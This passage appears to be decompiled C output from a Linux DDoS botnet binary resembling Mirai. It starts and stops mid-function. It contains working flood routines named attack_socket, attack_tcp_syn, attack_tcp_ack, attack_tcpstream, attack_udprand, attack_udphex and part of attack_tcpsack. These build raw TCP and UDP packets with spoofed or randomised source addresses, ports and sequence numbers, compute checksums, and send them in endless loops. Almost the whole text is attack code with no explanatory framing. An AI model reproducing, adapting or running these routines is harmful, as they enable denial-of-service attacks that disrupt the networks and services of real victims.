          __addr->sa_family = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          sendto(__fd,__buf,(long)iVar11 + 0x34,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_socket @ 00402d47 ----

void attack_socket(undefined8 param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  ushort uVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined1 *__buf;
  int *piVar5;
  int *piVar6;
  time_t tVar7;
  ssize_t sVar8;
  ulong __size;
  long lVar9;
  undefined1 *puVar10;
  fd_set *pfVar11;
  ulong uVar12;
  byte bVar13;
  int local_2fc0 [2];
  timeval local_2fb8;
  sockaddr local_2fa8;
  fd_set local_2f98;
  int local_2f18 [3000];
  int local_38 [2];
  
  bVar13 = 0;
  uVar2 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar12 = (ulong)uVar2;
  uVar1 = attack_get_opt_int(param_3,param_4,7,0xffff);
  __size = (ulong)(ushort)uVar2;
  __buf = (undefined1 *)malloc(__size);
  local_2fa8.sa_data._0_2_ = uVar1 << 8 | uVar1 >> 8;
  local_2fa8.sa_family = 2;
  local_2fa8.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
  puVar10 = __buf;
  for (; piVar5 = local_2f18, __size != 0; __size = __size - 1) {
    *puVar10 = 0;
    puVar10 = puVar10 + (ulong)bVar13 * -2 + 1;
  }
  do {
    *piVar5 = -1;
    piVar6 = piVar5 + 3;
    piVar5[1] = 0;
    piVar5[2] = 0;
    piVar5 = piVar6;
  } while (piVar6 != local_38);
  do {
    local_2fc0[1] = 4;
    local_2fc0[0] = 0;
    piVar5 = local_2f18;
    do {
      iVar3 = piVar5[1];
      if (iVar3 == 1) {
        iVar3 = *piVar5;
        local_2fb8.tv_usec = 10;
        pfVar11 = &local_2f98;
        for (lVar9 = 0x20; lVar9 != 0; lVar9 = lVar9 + -1) {
          *(undefined4 *)pfVar11->fds_bits = 0;
          pfVar11 = (fd_set *)((long)pfVar11 + (ulong)bVar13 * -8 + 4);
        }
        local_2fb8.tv_sec = 0;
        local_2f98.fds_bits[iVar3 / 0x40] = 1L << ((byte)iVar3 & 0x3f);
        iVar4 = select(iVar3 + 1,(fd_set *)0x0,&local_2f98,(fd_set *)0x0,&local_2fb8);
        if (iVar4 == 1) {
          getsockopt(iVar3,1,4,local_2fc0,(socklen_t *)(local_2fc0 + 1));
          if (local_2fc0[0] == 0) {
            piVar5[1] = 2;
          }
          else {
LAB_00402fad:
            close(iVar3);
            piVar5[1] = 0;
LAB_00402fb9:
            piVar5[2] = 0;
          }
        }
        else {
          if (iVar4 == -1) {
            close(iVar3);
            piVar5[1] = 0;
            piVar5[2] = 0;
          }
          iVar4 = piVar5[2];
          tVar7 = time((time_t *)0x0);
          if ((long)(ulong)(iVar4 + 5) < tVar7) goto LAB_00402fad;
        }
      }
      else if (iVar3 == 2) {
        if ((short)uVar12 == 1) {
          iVar3 = rand();
          uVar12 = (ulong)(iVar3 % 400 + 500);
        }
        rand_str(__buf,uVar12 & 0xffff);
        iVar3 = *piVar5;
        sVar8 = send(iVar3,__buf,uVar12 & 0xffff,0x4000);
        if ((sVar8 == -1) && (piVar6 = __errno_location(), *piVar6 != 0xb)) goto LAB_00402fad;
      }
      else if (iVar3 == 0) {
        iVar3 = socket(2,1,0);
        *piVar5 = iVar3;
        if (iVar3 != -1) {
          uVar2 = fcntl(iVar3,3,0);
          fcntl(iVar3,4,(ulong)(uVar2 | 0x800));
          piVar6 = __errno_location();
          *piVar6 = 0;
          iVar4 = connect(iVar3,&local_2fa8,0x10);
          if ((iVar4 != -1) || (*piVar6 != 0x73)) {
            close(iVar3);
            goto LAB_00402fb9;
          }
          piVar5[1] = 1;
          tVar7 = time((time_t *)0x0);
          piVar5[2] = (int)tVar7;
        }
      }
      piVar5 = piVar5 + 3;
    } while (piVar5 != local_38);
  } while( true );
}

// ---- attack_tcp_syn @ 00402fd0 ----

void attack_tcp_syn(uint param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  short sVar4;
  short sVar5;
  short sVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  short sVar14;
  undefined2 uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int __fd;
  int iVar19;
  undefined4 uVar20;
  uint uVar21;
  uint uVar22;
  void *pvVar23;
  undefined1 *puVar24;
  long lVar25;
  sockaddr *__addr;
  char local_7c;
  int local_3c [3];
  
  pvVar23 = calloc((ulong)(param_1 & 0xff),8);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  sVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_3c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,local_3c,4);
    if (iVar19 != -1) {
      for (local_3c[0] = 0; local_3c[0] < (int)(param_1 & 0xff); local_3c[0] = local_3c[0] + 1) {
        lVar25 = (long)local_3c[0];
        puVar24 = (undefined1 *)calloc(0x80,1);
        *puVar24 = 0x45;
        *(undefined1 **)((long)pvVar23 + lVar25 * 8) = puVar24;
        puVar24[1] = uVar1;
        *(undefined2 *)(puVar24 + 2) = 0x3c00;
        puVar24[8] = uVar2;
        *(ushort *)(puVar24 + 4) = CONCAT11((char)sVar4,(char)((ushort)sVar4 >> 8));
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        puVar24[9] = 6;
        *(uint *)(puVar24 + 0x18) = (uint)(ushort)((ushort)iVar16 << 8 | (ushort)iVar16 >> 8);
        *(int *)(puVar24 + 0xc) = iVar18;
        *(undefined2 *)(puVar24 + 0x28) = 0x402;
        *(undefined4 *)(puVar24 + 0x10) = *(undefined4 *)(param_2 + 0x10 + lVar25 * 0x18);
        *(ushort *)(puVar24 + 0x14) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        *(ushort *)(puVar24 + 0x16) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar24 + 0x20) =
             (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 | (uVar9 & 1) << 0xb
             | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar24 + 0x20) & 0xc00f;
        uVar13 = rand_next();
        *(undefined4 *)(puVar24 + 0x2c) = 0xa080204;
        sVar14 = (uVar13 & 0xf) + 0x578;
        *(ushort *)(puVar24 + 0x2a) = CONCAT11((char)sVar14,(char)((ushort)sVar14 >> 8));
        uVar20 = rand_next();
        *(undefined4 *)(puVar24 + 0x30) = uVar20;
        *(undefined8 *)(puVar24 + 0x34) = 0x603030100000000;
      }
      local_7c = (char)uVar7;
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(param_1 & 0xff); local_3c[0] = local_3c[0] + 1) {
          __buf = *(void **)((long)pvVar23 + (long)local_3c[0] * 8);
          lVar25 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            uVar22 = *(uint *)(lVar25 + 0x10);
            uVar21 = rand_next();
            uVar22 = (uVar21 >> (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                     (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 << 0x18);
            *(uint *)((long)__buf + 0x10) =
                 uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                 uVar22 * 0x1000000;
          }
          if (iVar18 == -1) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar20;
          }
          if (sVar4 == -1) {
            uVar15 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar15;
          }
          if (sVar5 == -1) {
            uVar15 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar15;
          }
          if (sVar6 == -1) {
            uVar15 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar15;
          }
          if (iVar16 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar20;
          }
          if (iVar17 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar20;
          }
          if (local_7c != '\0') {
            uVar15 = rand_next();
            *(undefined2 *)((long)__buf + 0x26) = uVar15;
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar15 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 0x24) = 0;
          *(undefined2 *)((long)__buf + 10) = uVar15;
          uVar15 = checksum_tcpudp(__buf,(long)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((long)__buf + 0x24) = uVar15;
          __addr = (sockaddr *)((long)local_3c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_ack @ 0040345b ----

void attack_tcp_ack(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int __fd;
  int iVar19;
  uint uVar20;
  uint uVar21;
  undefined4 uVar22;
  void *pvVar23;
  undefined1 *puVar24;
  long lVar25;
  sockaddr *__addr;
  char local_88;
  int local_3c [3];
  
  pvVar23 = calloc((ulong)param_1,8);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  iVar18 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_3c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,local_3c,4);
    if (iVar19 != -1) {
      local_88 = (char)uVar10;
      for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
        lVar25 = (long)local_3c[0];
        puVar24 = (undefined1 *)calloc(0x5e6,1);
        *puVar24 = 0x45;
        *(undefined1 **)((long)pvVar23 + lVar25 * 8) = puVar24;
        puVar24[1] = uVar1;
        puVar24[8] = uVar2;
        *(ushort *)(puVar24 + 2) =
             CONCAT11((char)(iVar17 + 0x28),(char)((uint)(iVar17 + 0x28) >> 8));
        *(ushort *)(puVar24 + 4) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        puVar24[9] = 6;
        *(uint *)(puVar24 + 0x18) = (uint)(ushort)((ushort)iVar15 << 8 | (ushort)iVar15 >> 8);
        *(int *)(puVar24 + 0xc) = iVar18;
        *(undefined4 *)(puVar24 + 0x10) = *(undefined4 *)(param_2 + 0x10 + lVar25 * 0x18);
        *(ushort *)(puVar24 + 0x14) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar24 + 0x16) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        *(ushort *)(puVar24 + 0x20) =
             (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar24 + 0x20) & 0xc00f;
        uVar14 = rand_next();
        *(undefined2 *)(puVar24 + 0x22) = uVar14;
        if (local_88 != '\0') {
          puVar24[0x21] = puVar24[0x21] | 8;
        }
        rand_str(puVar24 + 0x28,iVar17);
      }
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
          __buf = *(void **)((long)pvVar23 + (long)local_3c[0] * 8);
          lVar25 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            uVar21 = *(uint *)(lVar25 + 0x10);
            uVar20 = rand_next();
            uVar21 = (uVar20 >> (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                     (uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                     uVar21 << 0x18);
            *(uint *)((long)__buf + 0x10) =
                 uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                 uVar21 * 0x1000000;
          }
          if (iVar18 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar22;
          }
          if (sVar5 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar14;
          }
          if (sVar6 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar14;
          }
          if (sVar7 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar14;
          }
          if (iVar15 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar22;
          }
          if (iVar16 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar22;
          }
          if (cVar4 != '\0') {
            rand_str((long)__buf + 0x28,iVar17);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 0x24) = 0;
          *(undefined2 *)((long)__buf + 10) = uVar14;
          uVar14 = checksum_tcpudp(__buf,(long)__buf + 0x14,
                                   CONCAT11((char)(iVar17 + 0x14),(char)((uint)(iVar17 + 0x14) >> 8)
                                           ),iVar17 + 0x14);
          *(undefined2 *)((long)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)((long)local_3c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)iVar17 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcpstream @ 00403918 ----

void attack_tcpstream(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int __fd;
  int iVar19;
  uint uVar20;
  uint uVar21;
  undefined4 uVar22;
  void *pvVar23;
  undefined1 *puVar24;
  long lVar25;
  sockaddr *__addr;
  char cStack_88;
  int aiStack_3c [3];
  
  pvVar23 = calloc((ulong)param_1,8);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  iVar18 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    aiStack_3c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,aiStack_3c,4);
    if (iVar19 != -1) {
      cStack_88 = (char)uVar10;
      for (aiStack_3c[0] = 0; aiStack_3c[0] < (int)(uint)param_1; aiStack_3c[0] = aiStack_3c[0] + 1)
      {
        lVar25 = (long)aiStack_3c[0];
        puVar24 = (undefined1 *)calloc(0x5e6,1);
        *puVar24 = 0x45;
        *(undefined1 **)((long)pvVar23 + lVar25 * 8) = puVar24;
        puVar24[1] = uVar1;
        puVar24[8] = uVar2;
        *(ushort *)(puVar24 + 2) =
             CONCAT11((char)(iVar17 + 0x28),(char)((uint)(iVar17 + 0x28) >> 8));
        *(ushort *)(puVar24 + 4) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        puVar24[9] = 6;
        *(uint *)(puVar24 + 0x18) = (uint)(ushort)((ushort)iVar15 << 8 | (ushort)iVar15 >> 8);
        *(int *)(puVar24 + 0xc) = iVar18;
        *(undefined4 *)(puVar24 + 0x10) = *(undefined4 *)(param_2 + 0x10 + lVar25 * 0x18);
        *(ushort *)(puVar24 + 0x14) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar24 + 0x16) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        *(ushort *)(puVar24 + 0x20) =
             (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar24 + 0x20) & 0xc00f;
        uVar14 = rand_next();
        *(undefined2 *)(puVar24 + 0x22) = uVar14;
        if (cStack_88 != '\0') {
          puVar24[0x21] = puVar24[0x21] | 8;
        }
        rand_str(puVar24 + 0x28,iVar17);
      }
      do {
        for (aiStack_3c[0] = 0; aiStack_3c[0] < (int)(uint)param_1;
            aiStack_3c[0] = aiStack_3c[0] + 1) {
          __buf = *(void **)((long)pvVar23 + (long)aiStack_3c[0] * 8);
          lVar25 = (long)aiStack_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            uVar21 = *(uint *)(lVar25 + 0x10);
            uVar20 = rand_next();
            uVar21 = (uVar20 >> (*(byte *)(param_2 + 0x14 + (long)aiStack_3c[0] * 0x18) & 0x1f)) +
                     (uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                     uVar21 << 0x18);
            *(uint *)((long)__buf + 0x10) =
                 uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                 uVar21 * 0x1000000;
          }
          if (iVar18 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar22;
          }
          if (sVar5 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar14;
          }
          if (sVar6 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar14;
          }
          if (sVar7 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar14;
          }
          if (iVar15 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar22;
          }
          if (iVar16 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar22;
          }
          if (cVar4 != '\0') {
            rand_str((long)__buf + 0x28,iVar17);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 0x24) = 0;
          *(undefined2 *)((long)__buf + 10) = uVar14;
          uVar14 = checksum_tcpudp(__buf,(long)__buf + 0x14,
                                   CONCAT11((char)(iVar17 + 0x14),(char)((uint)(iVar17 + 0x14) >> 8)
                                           ),iVar17 + 0x14);
          *(undefined2 *)((long)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)((long)aiStack_3c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)iVar17 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udprand @ 0040391d ----

void attack_udprand(byte param_1,sockaddr *param_2,undefined1 param_3,undefined8 param_4)

{
  char cVar1;
  short sVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  int __fd;
  uint uVar6;
  uint uVar7;
  void *pvVar8;
  undefined *__buf;
  long lVar9;
  size_t __n;
  ushort uVar10;
  sockaddr local_48;
  
  pvVar8 = calloc((ulong)param_1,4);
  sVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,0,0x400);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  uVar10 = uVar3 << 8 | uVar3 >> 8;
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (uVar3 == 0xffff) {
    uVar10 = rand_next();
  }
  lVar9 = 0;
  while( true ) {
    if ((int)(uint)param_1 <= (int)lVar9) {
      __buf = &DAT_0047f000;
      __n = 0x32;
      if (cVar1 != '\0') {
        __n = (size_t)uVar4;
        __buf = (undefined *)malloc((long)(int)(uVar4 + 1));
        rand_str(__buf,(uint)uVar4);
      }
      do {
        for (lVar9 = 0; (int)lVar9 < (int)(uint)param_1; lVar9 = lVar9 + 1) {
          send(*(int *)((long)pvVar8 + lVar9 * 4),__buf,__n,0x4000);
        }
      } while( true );
    }
    uVar5 = CONCAT11((char)sVar2,(char)((ushort)sVar2 >> 8));
    if (sVar2 == -1) {
      uVar5 = rand_next();
    }
    *(undefined2 *)param_2->sa_data = uVar5;
    __fd = socket(2,2,0);
    *(int *)((long)pvVar8 + lVar9 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_data._0_2_ = uVar10;
    local_48.sa_family = 2;
    local_48.sa_data._2_4_ = 0;
    bind(__fd,&local_48,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar7._0_2_ = param_2[1].sa_family;
      uVar7._2_1_ = param_2[1].sa_data[0];
      uVar7._3_1_ = param_2[1].sa_data[1];
      uVar6 = rand_next();
      uVar7 = (uVar6 >> (param_2[1].sa_data[2] & 0x1fU)) +
              (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18);
      *(uint *)(param_2->sa_data + 2) =
           uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 * 0x1000000;
    }
    lVar9 = lVar9 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_udphex @ 00403af8 ----

void attack_udphex(byte param_1,sockaddr *param_2,undefined1 param_3,undefined8 param_4)

{
  char cVar1;
  short sVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  int __fd;
  uint uVar6;
  uint uVar7;
  void *pvVar8;
  void *pvVar9;
  void *pvVar10;
  long lVar11;
  ushort uVar12;
  sockaddr local_48;
  
  pvVar8 = calloc((ulong)param_1,8);
  pvVar9 = calloc((ulong)param_1,4);
  sVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  uVar12 = uVar3 << 8 | uVar3 >> 8;
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (uVar3 == 0xffff) {
    uVar12 = rand_next();
  }
  lVar11 = 0;
  while( true ) {
    if ((int)(uint)param_1 <= (int)lVar11) {
      do {
        for (lVar11 = 0; (int)lVar11 < (int)(uint)param_1; lVar11 = lVar11 + 1) {
          pvVar10 = *(void **)((long)pvVar8 + lVar11 * 8);
          if (cVar1 != '\0') {
            rand_str(pvVar10,uVar4);
          }
          send(*(int *)((long)pvVar9 + lVar11 * 4),pvVar10,(ulong)uVar4,0x4000);
        }
      } while( true );
    }
    rand();
    pvVar10 = calloc(0xffff,1);
    *(void **)((long)pvVar8 + lVar11 * 8) = pvVar10;
    uVar5 = CONCAT11((char)sVar2,(char)((ushort)sVar2 >> 8));
    if (sVar2 == -1) {
      uVar5 = rand_next();
    }
    *(undefined2 *)param_2->sa_data = uVar5;
    __fd = socket(2,2,0);
    *(int *)((long)pvVar9 + lVar11 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_data._0_2_ = uVar12;
    local_48.sa_family = 2;
    local_48.sa_data._2_4_ = 0;
    bind(__fd,&local_48,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar7._0_2_ = param_2[1].sa_family;
      uVar7._2_1_ = param_2[1].sa_data[0];
      uVar7._3_1_ = param_2[1].sa_data[1];
      uVar6 = rand_next();
      uVar7 = (uVar6 >> (param_2[1].sa_data[2] & 0x1fU)) +
              (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18);
      *(uint *)(param_2->sa_data + 2) =
           uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 * 0x1000000;
    }
    lVar11 = lVar11 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_tcpsack @ 00403ce3 ----

void attack_tcpsack(uint param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  short sVar4;
  short sVar5;
  short sVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  short sVar14;
  undefined2 uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int __fd;
  int iVar19;
  undefined4 uVar20;
  uint uVar21;
  uint uVar22;
  void *pvVar23;
  undefined1 *puVar24;
  sockaddr *__addr;
  long lVar25;
  char local_74;
  int local_3c [3];
  
  pvVar23 = calloc((ulong)(param_1 & 0xff),8);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
